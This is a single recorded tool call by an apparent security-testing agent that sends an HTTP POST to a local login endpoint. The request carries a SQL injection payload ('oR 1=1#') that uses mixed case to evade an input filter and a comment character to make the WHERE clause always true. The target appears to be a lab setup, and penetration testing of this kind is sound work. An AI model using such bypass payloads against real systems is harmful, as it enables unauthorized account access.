# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, oR绕过is_safe_input大小写检测，#终止后续条件使WHERE恒真","directly_call_identifier":"sqli_bypass_mixedcase_comment","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=emp%27%20oR%201%3D1%23\u0026password=x\u0026role=employee","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/login"}}
```

